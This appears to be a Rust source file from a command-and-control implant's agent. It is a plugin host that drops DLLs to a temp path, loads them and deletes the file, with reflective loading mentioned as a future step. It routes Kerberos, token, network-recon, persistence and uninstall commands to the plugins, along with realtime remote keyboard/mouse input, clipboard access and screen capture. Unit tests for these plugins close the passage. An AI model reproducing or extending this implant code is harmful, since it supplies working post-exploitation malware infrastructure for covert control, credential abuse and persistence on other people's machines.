//! Specter plugin host: load, validate, dispatch, and unload native plugins.
//!
//! Plugins are delivered through `CommandAsset` (SHA-256 checked by the asset
//! store). This pilot uses the Windows loader on a temporary copy, then removes
//! the file when possible; the versioned C ABI keeps Rust types out of the DLL
//! boundary. Reflective loading can replace the file-backed loader later.

#![allow(unsafe_code)]
// Unit tests route Kerberos through the in-tree implementation, so the host
// module's entrypoints are intentionally unused in the test target only.
#![allow(dead_code)]

use std::alloc::{Layout, alloc, dealloc};
use std::cell::RefCell;
use std::collections::{HashMap, HashSet};
use std::ffi::c_void;
use std::os::windows::ffi::OsStrExt;
use std::path::PathBuf;
use std::ptr;
use std::sync::{LazyLock, Mutex};
use std::time::Duration;

use red_cell_common::demon::DemonCommand;
use specter_plugin_api::{
    EXPORT_HANDLE, EXPORT_INIT, EXPORT_MANIFEST, EXPORT_REALTIME, EXPORT_SHUTDOWN, HostApi,
    PLUGIN_ABI_VERSION, PLUGIN_ARCH_X64, PLUGIN_STATUS_OK, PLUGIN_STATUS_UNSUPPORTED,
    PluginHandleFn, PluginInitFn, PluginManifestFn, PluginRealtimeFn, PluginShutdownFn,
};
use tracing::{debug, error, info, warn};

use crate::dispatch::{DispatchResult, Response, error_output_response};
use crate::dynapi;

/// Plugin name for the Kerberos pilot; must match the master asset slot.
const KERBEROS_PLUGIN: &str = "kerberos";
/// Plugin name for the token-management pilot.
const TOKEN_PLUGIN: &str = "token";
/// Plugin name for the network-enumeration pilot.
const NET_PLUGIN: &str = "recon";
/// Plugin name for the realtime clipboard (KCP channel 2610) plugin.
pub(crate) const CLIPBOARD_RT_PLUGIN: &str = "clip-rt";
/// Plugin name for the realtime keyboard/mouse input (KCP channel 2600) plugin.
pub(crate) const INPUT_RT_PLUGIN: &str = "input-rt";
/// Plugin name for the persistence subsystem (CommandPersist + CommandUninstall).
const PERSIST_PLUGIN: &str = "persist";
/// Plugin name for the U4 screen capture/encode pilot.
pub(crate) const SCREEN_CAPTURE_PLUGIN: &str = "screen-capture";
/// Upper bound on manifest command ids, to reject corrupt metadata.
const MAX_MANIFEST_COMMANDS: usize = 256;
/// Upper bound on manifest name length.
const MAX_MANIFEST_NAME: usize = 64;

thread_local! {
    /// Commands registered by the plugin currently running `specter_plugin_init`.
    static REGISTERED_COMMANDS: RefCell<HashSet<u32>> = RefCell::new(HashSet::new());
    /// Chunks emitted by the plugin during the current `handle` call.
    static EMITTED_CHUNKS: RefCell<Vec<(u32, Vec<u8>)>> = const { RefCell::new(Vec::new()) };
}

/// Host-provided allocator for plugin output buffers.
unsafe extern "C" fn host_alloc(size: usize) -> *mut u8 {
    let size = size.max(1);
    let Ok(layout) = Layout::from_size_align(size, 1) else {
        return ptr::null_mut();
    };
    // SAFETY: layout is valid and has non-zero size.
    unsafe { alloc(layout) }
}

/// Host-provided deallocator for plugin output buffers.
unsafe extern "C" fn host_free(pointer: *mut u8, size: usize) {
    if pointer.is_null() {
        return;
    }
    let size = size.max(1);
    if let Ok(layout) = Layout::from_size_align(size, 1) {
        // SAFETY: pointer/size came from host_alloc with the same layout.
        unsafe { dealloc(pointer, layout) };
    }
}

/// Relay plugin log lines into the agent's tracing subscriber.
unsafe extern "C" fn host_log(level: u32, message: *const u8, len: usize) {
    if message.is_null() && len != 0 {
        return;
    }
    let bytes = if len == 0 {
        &[][..]
    } else {
        // SAFETY: plugin guarantees message is readable for len bytes.
        unsafe { std::slice::from_raw_parts(message, len) }
    };
    let text = String::from_utf8_lossy(bytes);
    match level {
        0 => debug!(target: "plugin", "{text}"),
        1 => info!(target: "plugin", "{text}"),
        2 => warn!(target: "plugin", "{text}"),
        _ => error!(target: "plugin", "{text}"),
    }
}

/// Cooperative sleep callback.
unsafe extern "C" fn host_sleep(ms: u32) {
    std::thread::sleep(Duration::from_millis(u64::from(ms)));
}

/// Record a command id registered during plugin initialization.
unsafe extern "C" fn host_register_command(command_id: u32) -> i32 {
    REGISTERED_COMMANDS.with(|commands| {
        commands.borrow_mut().insert(command_id);
    });
    0
}

/// Queue a response chunk emitted during plugin handling.
unsafe extern "C" fn host_emit_chunk(command_id: u32, data: *const u8, len: usize) -> i32 {
    if data.is_null() && len != 0 {
        return -1;
    }
    let bytes = if len == 0 {
        Vec::new()
    } else {
        // SAFETY: plugin guarantees data is readable for len bytes.
        unsafe { std::slice::from_raw_parts(data, len) }.to_vec()
    };
    EMITTED_CHUNKS.with(|chunks| chunks.borrow_mut().push((command_id, bytes)));
    0
}

/// Static HostApi table passed to every plugin.
static HOST_API: HostApi = HostApi {
    version: PLUGIN_ABI_VERSION,
    size: std::mem::size_of::<HostApi>() as u32,
    alloc: Some(host_alloc),
    free: Some(host_free),
    log: Some(host_log),
    sleep_ms: Some(host_sleep),
    register_command: Some(host_register_command),
    emit_chunk: Some(host_emit_chunk),
};

/// A successfully loaded and initialized plugin.
struct LoadedPlugin {
    /// Windows module handle returned by `LoadLibraryW`.
    module: *mut c_void,
    /// Plugin command dispatcher.
    handle: PluginHandleFn,
    /// Optional shutdown export.
    shutdown: Option<PluginShutdownFn>,
    /// Optional realtime-channel export (`specter_plugin_realtime`).
    realtime: Option<PluginRealtimeFn>,
    /// Commands advertised by the manifest and confirmed by `register_command`.
    commands: HashSet<u32>,
    /// Temporary DLL path that could not be deleted while loaded.
    temp_path: Option<PathBuf>,
}

// SAFETY: access is serialized by the global plugin mutex; the raw module
// handle is only passed back to the loader after the plugin is quiescent.
unsafe impl Send for LoadedPlugin {}

/// Loaded plugins keyed by their asset/plugin name.
static PLUGINS: LazyLock<Mutex<HashMap<String, LoadedPlugin>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

/// Resolve a typed export from a loaded module.
unsafe fn resolve_export<T: Copy>(module: *mut c_void, name: &[u8]) -> Option<T> {
    let raw = dynapi::get_proc_address(module, name.as_ptr())?;
    debug_assert_eq!(std::mem::size_of::<T>(), std::mem::size_of_val(&raw));
    // SAFETY: caller chooses the signature matching the exported symbol.
    Some(unsafe { std::mem::transmute_copy(&raw) })
}

/// Best-effort cleanup after a failed load.
fn cleanup_failed_load(module: *mut c_void, temp_path: &Option<PathBuf>) {
    if !module.is_null() {
        dynapi::free_library(module);
    }
    if let Some(path) = temp_path {
        let _ = std::fs::remove_file(path);
    }
}

/// Load, validate, and initialize a plugin from the asset store.
fn load_plugin(name: &str) -> Result<LoadedPlugin, String> {
    let image = crate::dispatch::asset::object(name)?;
    let temp_path = std::env::temp_dir().join(format!(
        "sp_{}_{:016x}.dll",
        std::process::id(),
        rand::random::<u64>()
    ));
    if let Err(error) = std::fs::write(&temp_path, image.as_ref()) {
        return Err(format!("write plugin temp file failed: {error}"));
    }
    let wide: Vec<u16> = temp_path.as_os_str().encode_wide().chain(std::iter::once(0)).collect();
    let module = dynapi::load_library_w(wide.as_ptr());
    if module.is_null() {
        let _ = std::fs::remove_file(&temp_path);
        return Err("LoadLibraryW failed for plugin DLL".to_owned());
    }
    // Windows may allow deleting the file while the image is mapped; if not,
    // retain the path and delete it after FreeLibrary during shutdown.
    let temp_path = if std::fs::remove_file(&temp_path).is_ok() { None } else { Some(temp_path) };

    // SAFETY: exports were resolved from the module just loaded above.
    let manifest_function =
        match unsafe { resolve_export::<PluginManifestFn>(module, EXPORT_MANIFEST) } {
            Some(function) => function,
            None => {
                cleanup_failed_load(module, &temp_path);
                return Err("plugin missing specter_plugin_manifest".to_owned());
            }
        };
    // SAFETY: manifest_function has the documented plugin signature.
    let manifest_pointer = unsafe { manifest_function() };
    if manifest_pointer.is_null() {
        cleanup_failed_load(module, &temp_path);
        return Err("plugin manifest pointer is null".to_owned());
    }
    // SAFETY: plugin returns a valid manifest pointer for its lifetime.
    let manifest = unsafe { &*manifest_pointer };
    if manifest.abi_version != PLUGIN_ABI_VERSION || manifest.arch != PLUGIN_ARCH_X64 {
        cleanup_failed_load(module, &temp_path);
        return Err(format!(
            "plugin ABI/arch mismatch: abi={} arch=0x{:x}",
            manifest.abi_version, manifest.arch
        ));
    }
    if manifest.name == 0
        || manifest.name_len as usize > MAX_MANIFEST_NAME
        || manifest.commands == 0
        || manifest.command_count as usize > MAX_MANIFEST_COMMANDS
    {
        cleanup_failed_load(module, &temp_path);
        return Err("plugin manifest name/commands invalid".to_owned());
    }
    // SAFETY: manifest name points to manifest.name_len valid bytes.
    let manifest_name = unsafe {
        std::slice::from_raw_parts(manifest.name as *const u8, manifest.name_len as usize)
    };
    if manifest_name != name.as_bytes() {
        cleanup_failed_load(module, &temp_path);
        return Err(format!(
            "plugin manifest name mismatch: expected `{name}`, got `{}`",
            String::from_utf8_lossy(manifest_name)
        ));
    }
    // SAFETY: command list points to command_count u32 values.
    let manifest_commands = unsafe {
        std::slice::from_raw_parts(manifest.commands as *const u32, manifest.command_count as usize)
    };
    let manifest_set: HashSet<u32> = manifest_commands.iter().copied().collect();
    if manifest_set.is_empty() {
        cleanup_failed_load(module, &temp_path);
        return Err("plugin manifest advertises no commands".to_owned());
    }

    // SAFETY: exports are from the loaded plugin module.
    let init = match unsafe { resolve_export::<PluginInitFn>(module, EXPORT_INIT) } {
        Some(function) => function,
        None => {
            cleanup_failed_load(module, &temp_path);
            return Err("plugin missing specter_plugin_init".to_owned());
        }
    };
    // SAFETY: handle is required for every plugin.
    let handle = match unsafe { resolve_export::<PluginHandleFn>(module, EXPORT_HANDLE) } {
        Some(function) => function,
        None => {
            cleanup_failed_load(module, &temp_path);
            return Err("plugin missing specter_plugin_handle".to_owned());
        }
    };
    // SAFETY: shutdown is optional.
    let shutdown = unsafe { resolve_export::<PluginShutdownFn>(module, EXPORT_SHUTDOWN) };
    // SAFETY: realtime is optional; only plugins that need KCP channels export it.
    let realtime = unsafe { resolve_export::<PluginRealtimeFn>(module, EXPORT_REALTIME) };

    REGISTERED_COMMANDS.with(|commands| commands.borrow_mut().clear());
    // SAFETY: init receives the process-lifetime HostApi table.
    let status = unsafe { init(&HOST_API) };
    if status != PLUGIN_STATUS_OK {
        cleanup_failed_load(module, &temp_path);
        return Err(format!("plugin init failed with status {status}"));
    }
    let registered = REGISTERED_COMMANDS.with(|commands| {
        let mut borrowed = commands.borrow_mut();
        std::mem::take(&mut *borrowed)
    });
    if registered != manifest_set {
        if let Some(shutdown) = shutdown {
            // SAFETY: init succeeded, so shutdown may be called.
            unsafe { shutdown() };
        }
        cleanup_failed_load(module, &temp_path);
        return Err("registered commands do not match plugin manifest".to_owned());
    }
    Ok(LoadedPlugin { module, handle, shutdown, realtime, commands: manifest_set, temp_path })
}

/// 确保指定插件已加载；返回原始加载错误，由调用方决定错误文本/是否回退。
fn ensure_plugin_loaded(name: &str) -> Result<(), String> {
    let mut plugins = PLUGINS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    if !plugins.contains_key(name) {
        match load_plugin(name) {
            Ok(plugin) => {
                info!(plugin = name, commands = plugin.commands.len(), "plugin loaded");
                plugins.insert(name.to_owned(), plugin);
            }
            Err(message) => {
                warn!(plugin = name, %message, "plugin load failed");
                return Err(message);
            }
        }
    }
    Ok(())
}

/// 屏幕流启动前的硬确认：两个实时插件必须都已加载并导出实时入口。
///
/// 不能等第一条 KCP 2600/2610 消息到达才发现插件缺失，否则用户会看到
/// 屏幕画面正常但键鼠/剪贴板完全无响应。任一插件失败即返回错误，调用方
/// 必须拒绝启动屏幕流并把错误回包给 master。
pub(crate) fn ensure_realtime_plugins() -> Result<(), String> {
    for name in [CLIPBOARD_RT_PLUGIN, INPUT_RT_PLUGIN] {
        ensure_plugin_loaded(name)
            .map_err(|message| format!("plugin `{name}` load failed: {message}"))?;
        let plugins = PLUGINS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
        let Some(plugin) = plugins.get(name) else {
            return Err(format!("plugin `{name}` unavailable after load"));
        };
        if plugin.realtime.is_none() {
            return Err(format!("plugin `{name}` does not export specter_plugin_realtime"));
        }
    }
    Ok(())
}

/// Confirm the screen-capture pilot plugin can load before entering the
/// plugin-backed capture path. Missing assets return a readable error.
pub(crate) fn ensure_screen_capture_plugin() -> Result<(), String> {
    ensure_plugin_loaded(SCREEN_CAPTURE_PLUGIN)
        .map_err(|message| format!("plugin `{SCREEN_CAPTURE_PLUGIN}` load failed: {message}"))?;
    Ok(())
}

/// U4 screen-capture pilot subcommands on `CommandNet`.
const STREAM_INIT: u32 = 20;
const STREAM_PUMP: u32 = 21;
const STREAM_STOP: u32 = 22;

/// Screen-capture plugin init result (width/height reported by the encoder).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) struct ScreenCaptureInitResult {
    /// Output width in pixels.
    pub width: u32,
    /// Output height in pixels.
    pub height: u32,
}

fn read_u32_le(buf: &[u8], offset: &mut usize) -> Option<u32> {
    let end = (*offset).checked_add(4)?;
    let bytes = buf.get(*offset..end)?;
    *offset = end;
    Some(u32::from_le_bytes(bytes.try_into().ok()?))
}

fn net_stream_payload(subcommand: u32, rest: &[u8]) -> Vec<u8> {
    let mut payload = Vec::with_capacity(4 + rest.len());
    payload.extend_from_slice(&subcommand.to_le_bytes());
    payload.extend_from_slice(rest);
    payload
}

fn screen_capture_call(subcommand: u32, rest: &[u8], expect_echo: bool) -> Result<Vec<u8>, String> {
    let result = call_plugin_raw(
        SCREEN_CAPTURE_PLUGIN,
        DemonCommand::CommandNet as u32,
        &net_stream_payload(subcommand, rest),
    )?;
    if result.status != PLUGIN_STATUS_OK {
        let message = String::from_utf8_lossy(&result.output).into_owned();
        return Err(if message.is_empty() {
            format!("screen-capture plugin returned status {}", result.status)
        } else {
            message
        });
    }
    if expect_echo {
        let mut offset = 0;
        let echoed = read_u32_le(&result.output, &mut offset)
            .ok_or("screen-capture plugin returned no subcommand header")?;
        if echoed != subcommand {
            return Err(format!("screen-capture plugin echoed wrong subcommand {echoed}"));
        }
        Ok(result.output[offset..].to_vec())
    } else {
        Ok(result.output)
    }
}

/// Initialize the screen-capture plugin with bounded capture parameters.
pub(crate) fn screen_capture_init(
    width_hint: u32,
    max_height: u32,
    monitor: u32,
    fps: u32,
) -> Result<ScreenCaptureInitResult, String> {
    let mut args = Vec::with_capacity(16);
    for value in [width_hint, max_height, monitor, fps] {
        args.extend_from_slice(&value.to_le_bytes());
    }
    let body = screen_capture_call(STREAM_INIT, &args, true)?;
    let mut offset = 0;
    let width = read_u32_le(&body, &mut offset).ok_or("screen-capture init missing width")?;
    let height = read_u32_le(&body, &mut offset).ok_or("screen-capture init missing height")?;
    if !body[offset..].is_empty() {
        return Err("screen-capture init returned trailing bytes".into());
    }
    Ok(ScreenCaptureInitResult { width, height })
}

/// Pump one batch of encoded `ScreenFrame` bytes from the capture plugin.
///
/// Returns `(frame_count, concatenated encoded frames)`. The caller validates
/// each frame with `ScreenFrame::decode`.
pub(crate) fn screen_capture_pump() -> Result<(u32, Vec<u8>), String> {
    let body = screen_capture_call(STREAM_PUMP, &[], true)?;
    let mut offset = 0;
    let count = read_u32_le(&body, &mut offset).ok_or("screen-capture pump missing frame count")?;
    let frames = body.get(offset..).unwrap_or(&[]).to_vec();
    Ok((count, frames))
}

/// Stop and release the plugin's capture pipeline.
pub(crate) fn screen_capture_stop() -> Result<(), String> {
    let _ = screen_capture_call(STREAM_STOP, &[], false)?;
    Ok(())
}

/// Dispatch one command to a named plugin, loading it on first use.
fn dispatch_named(name: &str, command_id: u32, payload: &[u8]) -> DispatchResult {
    let mut plugins = PLUGINS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    if !plugins.contains_key(name) {
        match load_plugin(name) {
            Ok(plugin) => {
                info!(plugin = name, commands = plugin.commands.len(), "plugin loaded");
                plugins.insert(name.to_owned(), plugin);
            }
            Err(message) => {
                warn!(plugin = name, %message, "plugin load failed");
                return error_output_response(&format!("plugin `{name}` load failed: {message}"));
            }
        }
    }
    let Some(plugin) = plugins.get(name) else {
        return error_output_response(&format!("plugin `{name}` unavailable"));
    };
    if !plugin.commands.contains(&command_id) {
        return error_output_response(&format!(
            "plugin `{name}` does not support command {command_id}"
        ));
    }
    EMITTED_CHUNKS.with(|chunks| chunks.borrow_mut().clear());
    let mut out_data: *mut u8 = ptr::null_mut();
    let mut out_len: usize = 0;
    // SAFETY: handle uses the validated ABI signature and payload is readable.
    let status = unsafe {
        (plugin.handle)(command_id, payload.as_ptr(), payload.len(), &mut out_data, &mut out_len)
    };
    let output = if out_data.is_null() || out_len == 0 {
        Vec::new()
    } else {
        // SAFETY: plugin allocated out_len bytes through host_alloc.
        let bytes = unsafe { std::slice::from_raw_parts(out_data, out_len) }.to_vec();
        // SAFETY: free with the same length the plugin allocated.
        unsafe { host_free(out_data, out_len) };
        bytes
    };
    let emitted = EMITTED_CHUNKS.with(|chunks| {
        let mut borrowed = chunks.borrow_mut();
        std::mem::take(&mut *borrowed)
    });
    if status != PLUGIN_STATUS_OK {
        let message = if output.is_empty() {
            format!("plugin returned status {status}")
        } else {
            String::from_utf8_lossy(&output).into_owned()
        };
        return error_output_response(&format!("plugin `{name}`: {message}"));
    }
    let Ok(command) = DemonCommand::try_from(command_id) else {
        return error_output_response(&format!("plugin `{name}` used unknown command id"));
    };
    let mut responses = Vec::new();
    if !output.is_empty() {
        responses.push(Response::new(command, output));
    }
    for (chunk_command_id, data) in emitted {
        if chunk_command_id != command_id {
            continue;
        }
        responses.push(Response::new(command, data));
    }
    match responses.len() {
        0 => error_output_response(&format!("plugin `{name}` returned no response data")),
        1 => DispatchResult::Respond(responses.remove(0)),
        _ => DispatchResult::MultiRespond(responses),
    }
}

/// Route `CommandKerberos` through the Kerberos plugin.
pub(crate) fn handle_kerberos(payload: &[u8]) -> DispatchResult {
    dispatch_named(KERBEROS_PLUGIN, DemonCommand::CommandKerberos as u32, payload)
}

/// Route `CommandToken` through the token plugin.
pub(crate) fn handle_token(payload: &[u8]) -> DispatchResult {
    dispatch_named(TOKEN_PLUGIN, DemonCommand::CommandToken as u32, payload)
}

/// Route `CommandNet` through the network enumeration plugin.
pub(crate) fn handle_net(payload: &[u8]) -> DispatchResult {
    dispatch_named(NET_PLUGIN, DemonCommand::CommandNet as u32, payload)
}

/// Raw plugin command output (ABI status + host-copied bytes).
struct RawPluginCall {
    /// Status returned by `specter_plugin_handle`.
    status: u32,
    /// Output bytes copied from the plugin allocation.
    output: Vec<u8>,
}

/// Call a named plugin command without interpreting the output as a Demon response.
fn call_plugin_raw(name: &str, command_id: u32, payload: &[u8]) -> Result<RawPluginCall, String> {
    let mut plugins = PLUGINS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    if !plugins.contains_key(name) {
        match load_plugin(name) {
            Ok(plugin) => {
                info!(plugin = name, commands = plugin.commands.len(), "plugin loaded");
                plugins.insert(name.to_owned(), plugin);
            }
            Err(message) => {
                warn!(plugin = name, %message, "plugin load failed");
                return Err(format!("plugin `{name}` load failed: {message}"));
            }
        }
    }
    let Some(plugin) = plugins.get(name) else {
        return Err(format!("plugin `{name}` unavailable"));
    };
    if !plugin.commands.contains(&command_id) {
        return Err(format!("plugin `{name}` does not support command {command_id}"));
    }
    let mut out_data: *mut u8 = ptr::null_mut();
    let mut out_len: usize = 0;
    // SAFETY: handle uses the validated ABI signature and payload is readable.
    let status = unsafe {
        (plugin.handle)(command_id, payload.as_ptr(), payload.len(), &mut out_data, &mut out_len)
    };
    let output = if out_data.is_null() || out_len == 0 {
        Vec::new()
    } else {
        // SAFETY: plugin allocated out_len bytes through host_alloc.
        let bytes = unsafe { std::slice::from_raw_parts(out_data, out_len) }.to_vec();
        // SAFETY: free with the same length the plugin allocated.
        unsafe { host_free(out_data, out_len) };
        bytes
    };
    Ok(RawPluginCall { status, output })
}

/// 把 persist 插件的 `[kind u8][text]` 结果映射回原有外层响应语义。
fn persist_result_response(name: &str, result: RawPluginCall) -> DispatchResult {
    if result.status != PLUGIN_STATUS_OK {
        let message = if result.output.is_empty() {
            format!("plugin returned status {}", result.status)
        } else {
            String::from_utf8_lossy(&result.output).into_owned()
        };
        return error_output_response(&format!("plugin `{name}`: {message}"));
    }
    let Some((&kind, text)) = result.output.split_first() else {
        return error_output_response(&format!("plugin `{name}` returned no response data"));
    };
    let text = String::from_utf8_lossy(text).into_owned();
    match kind {
        0 => crate::dispatch::text_output_response(&text),
        1 => error_output_response(&text),
        2 => match crate::dispatch::text_output_response(&text) {
            DispatchResult::Respond(response) => DispatchResult::RespondThenExit(response),
            other => other,
        },
        other => {
            error_output_response(&format!("plugin `{name}` returned unknown result kind {other}"))
        }
    }
}

/// Route `CommandPersist` through the persist plugin.
pub(crate) fn handle_persist(payload: &[u8]) -> DispatchResult {
    if let Err(message) = ensure_plugin_loaded(PERSIST_PLUGIN) {
        warn!(plugin = PERSIST_PLUGIN, %message, "persist plugin unavailable; refusing command");
        return error_output_response(&format!("plugin `{PERSIST_PLUGIN}` load failed: {message}"));
    }
    match call_plugin_raw(PERSIST_PLUGIN, DemonCommand::CommandPersist as u32, payload) {
        Ok(result) => persist_result_response(PERSIST_PLUGIN, result),
        Err(message) => error_output_response(&format!("plugin `{PERSIST_PLUGIN}`: {message}")),
    }
}

/// Route `CommandUninstall` through the persist plugin.
pub(crate) fn handle_uninstall(payload: &[u8]) -> DispatchResult {
    if let Err(message) = ensure_plugin_loaded(PERSIST_PLUGIN) {
        warn!(plugin = PERSIST_PLUGIN, %message, "persist plugin unavailable; refusing uninstall");
        return error_output_response(&format!("plugin `{PERSIST_PLUGIN}` load failed: {message}"));
    }
    match call_plugin_raw(PERSIST_PLUGIN, DemonCommand::CommandUninstall as u32, payload) {
        Ok(result) => persist_result_response(PERSIST_PLUGIN, result),
        Err(message) => error_output_response(&format!("plugin `{PERSIST_PLUGIN}`: {message}")),
    }
}

/// 实时通道消息的处理结果。
pub(crate) enum RealtimeOutcome {
    /// 插件未加载、未导出实时入口或不支持该通道；调用方应回落原生实现。
    Unavailable,
    /// 插件已处理；`Some(reply)` 为同通道回执字节，`None` 表示无需回执。
    Handled(Option<Vec<u8>>),
}

/// 把一条 KCP 实时下行消息交给命名插件处理（按需加载插件）。
pub(crate) fn handle_realtime(name: &str, channel: u32, payload: &[u8]) -> RealtimeOutcome {
    let mut plugins = PLUGINS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    if !plugins.contains_key(name) {
        match load_plugin(name) {
            Ok(plugin) => {
                info!(plugin = name, "realtime plugin loaded");
                plugins.insert(name.to_owned(), plugin);
            }
            Err(message) => {
                debug!(plugin = name, %message, "realtime plugin unavailable");
                return RealtimeOutcome::Unavailable;
            }
        }
    }
    let Some(plugin) = plugins.get(name) else {
        return RealtimeOutcome::Unavailable;
    };
    let Some(handler) = plugin.realtime else {
        return RealtimeOutcome::Unavailable;
    };
    let mut out_data: *mut u8 = ptr::null_mut();
    let mut out_len: usize = 0;
    // SAFETY: handler 是插件导出的 ABI 函数，payload 在调用期间保持有效。
    let status =
        unsafe { handler(channel, payload.as_ptr(), payload.len(), &mut out_data, &mut out_len) };
    if status == PLUGIN_STATUS_UNSUPPORTED {
        return RealtimeOutcome::Unavailable;
    }
    if status != PLUGIN_STATUS_OK {
        warn!(plugin = name, channel, status, "realtime plugin call failed");
        return RealtimeOutcome::Unavailable;
    }
    if out_data.is_null() || out_len == 0 {
        return RealtimeOutcome::Handled(None);
    }
    // SAFETY: 插件用 host_alloc 分配了 out_len 字节。
    let reply = unsafe { std::slice::from_raw_parts(out_data, out_len) }.to_vec();
    // SAFETY: 与 host_alloc 的长度一致。
    unsafe { host_free(out_data, out_len) };
    RealtimeOutcome::Handled(Some(reply))
}

/// Shut down and unload all plugins. Called on agent exit.
pub(crate) fn shutdown_all() {
    let mut plugins = PLUGINS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    for (name, plugin) in plugins.drain() {
        if let Some(shutdown) = plugin.shutdown {
            // SAFETY: plugin was initialized successfully and is still loaded.
            let status = unsafe { shutdown() };
            if status != PLUGIN_STATUS_OK {
                warn!(plugin = %name, status, "plugin shutdown returned non-zero");
            }
        }
        dynapi::free_library(plugin.module);
        if let Some(path) = plugin.temp_path {
            let _ = std::fs::remove_file(path);
        }
        info!(plugin = %name, "plugin unloaded");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn kerberos_plugin_loads_dispatches_and_shuts_down() {
        let payload = 0u32.to_le_bytes();
        let result = handle_kerberos(&payload);
        let DispatchResult::Respond(response) = result else {
            panic!("plugin should return one response, got {result:?}");
        };
        assert_eq!(response.command_id, DemonCommand::CommandKerberos as u32);
        assert!(response.payload.len() >= 8, "plugin response too short");
        assert_eq!(&response.payload[..4], &payload);
        shutdown_all();
    }

    #[test]
    fn token_plugin_loads_dispatches_and_shuts_down() {
        let list_subcommand = 3u32.to_le_bytes();
        let result = handle_token(&list_subcommand);
        let DispatchResult::Respond(response) = result else {
            panic!("token plugin should return one response, got {result:?}");
        };
        assert_eq!(response.command_id, DemonCommand::CommandToken as u32);
        assert!(response.payload.len() >= 4, "token plugin response too short");
        assert_eq!(&response.payload[..4], &list_subcommand);
        shutdown_all();
    }

    #[test]
    fn net_plugin_loads_dispatches_and_shuts_down() {
        let domain_subcommand = 1u32.to_le_bytes();
        let result = handle_net(&domain_subcommand);
        let DispatchResult::Respond(response) = result else {
            panic!("net plugin should return one response, got {result:?}");
        };
        assert_eq!(response.command_id, DemonCommand::CommandNet as u32);
        assert!(response.payload.len() >= 4, "net plugin response too short");
        assert_eq!(&response.payload[..4], &domain_subcommand);
        shutdown_all();
    }

    /// 实时剪贴板插件：加载真实 DLL，按 KCP 2610 调用可选实时入口并解码回执。
    #[test]
    fn clipboard_plugin_answers_realtime_channel() {
        use red_cell_common::clipboard::{
            ClipboardRequest, ClipboardStatus, decode_response, encode_request,
        };

        let payload =
            encode_request(&ClipboardRequest::get()).expect("clipboard Get request must encode");
        let outcome = handle_realtime(CLIPBOARD_RT_PLUGIN, 2610, &payload);
        let RealtimeOutcome::Handled(Some(reply)) = outcome else {
            panic!("clipboard plugin should answer realtime channel 2610");
        };
        let response = decode_response(&reply).expect("clipboard response must decode");
        assert_eq!(
            response.status,
            ClipboardStatus::Ok,
            "clipboard Get failed inside plugin: {}",
            response.text
        );
        // 插件不负责的通道必须返回 Unavailable，让宿主走原生回落。
        assert!(matches!(
            handle_realtime(CLIPBOARD_RT_PLUGIN, 9999, &payload),
            RealtimeOutcome::Unavailable
        ));
        // 非法载荷不能崩宿主，按 Unavailable 回落。
        assert!(matches!(
            handle_realtime(CLIPBOARD_RT_PLUGIN, 2610, &[0x00]),
            RealtimeOutcome::Unavailable
        ));
        shutdown_all();
    }

    /// 实时输入插件：真实 DLL 经 KCP 2600 上下文头消费零位移鼠标批次（无回执）。
    #[test]
    fn input_plugin_consumes_realtime_channel() {
        use red_cell_common::input::{InputBatch, InputEvent, encode};

        let batch = InputBatch::new(7, vec![InputEvent::MouseMoveRelative { dx: 0, dy: 0 }]);
        let payload = encode(&batch).expect("input batch must encode");
        let envelope = crate::dispatch::input::realtime_envelope(&payload);
        match handle_realtime(INPUT_RT_PLUGIN, 2600, &envelope) {
            RealtimeOutcome::Handled(None) => {}
            _ => panic!("input plugin must consume realtime channel 2600 without reply"),
        }
        // 非 2600 通道交给宿主按 Unavailable 处理。
        assert!(matches!(
            handle_realtime(INPUT_RT_PLUGIN, 2610, &envelope),
            RealtimeOutcome::Unavailable
        ));
        // 缺上下文头的裸批次必须被拒绝。
        assert!(matches!(
            handle_realtime(INPUT_RT_PLUGIN, 2600, &payload),
            RealtimeOutcome::Unavailable
        ));
        shutdown_all();
    }

    /// 持久化插件：真实 DLL 的解析错误经适配器包装成 BeaconOutput（与原协议一致）。
    #[test]
    fn persist_plugin_errors_are_wrapped_as_beacon_output() {
        // 只有 method=1、缺 op：插件返回结构化错误，宿主必须译成 BeaconOutput。
        let payload = 1u32.to_le_bytes();
        match handle_persist(&payload) {
            DispatchResult::Respond(response) => {
                assert_eq!(response.command_id, u32::from(DemonCommand::BeaconOutput));
                assert!(response.payload.len() > 8, "error payload should carry text");
            }
            other => panic!("expected BeaconOutput response, got {other:?}"),
        }
        // 卸载命令缺 spec 也必须走 BeaconOutput，且不触发退出。
        match handle_uninstall(&[0u8; 8]) {
            DispatchResult::Respond(response) => {
                assert_eq!(response.command_id, u32::from(DemonCommand::BeaconOutput));
            }
            other => panic!("expected BeaconOutput response, got {other:?}"),
        }
        shutdown_all();
    }

    /// 持久化插件的 kind=0/2 结果分别映射成 CommandOutput 与 RespondThenExit。
    #[test]
    fn persist_output_kinds_map_to_command_output_and_exit() {
        let ok = RawPluginCall { status: PLUGIN_STATUS_OK, output: [0u8, b'o', b'k'].to_vec() };
        match persist_result_response(PERSIST_PLUGIN, ok) {
            DispatchResult::Respond(response) => {
                assert_eq!(response.command_id, u32::from(DemonCommand::CommandOutput));
            }
            other => panic!("expected CommandOutput response, got {other:?}"),
        }
        let exit =
            RawPluginCall { status: PLUGIN_STATUS_OK, output: [2u8, b'b', b'y', b'e'].to_vec() };
        match persist_result_response(PERSIST_PLUGIN, exit) {
            DispatchResult::RespondThenExit(response) => {
                assert_eq!(response.command_id, u32::from(DemonCommand::CommandOutput));
            }
            other => panic!("expected RespondThenExit, got {other:?}"),
        }
    }

    #[test]
    fn realtime_plugins_are_confirmed_with_realtime_export() {
        ensure_realtime_plugins().expect("clip-rt and input-rt must load with realtime export");
        shutdown_all();
    }

    #[test]
    fn missing_plugin_returns_asset_error_without_partial_load() {
        let error = ensure_plugin_loaded("definitely-not-a-plugin")
            .expect_err("missing plugin asset must fail");
        assert!(
            error.contains("not available") || error.contains("load failed"),
            "unexpected plugin load error: {error}"
        );
    }

    #[test]
    fn screen_capture_plugin_loads_with_manifest() {
        ensure_screen_capture_plugin().expect("screen-capture test asset should load");
        shutdown_all();
    }

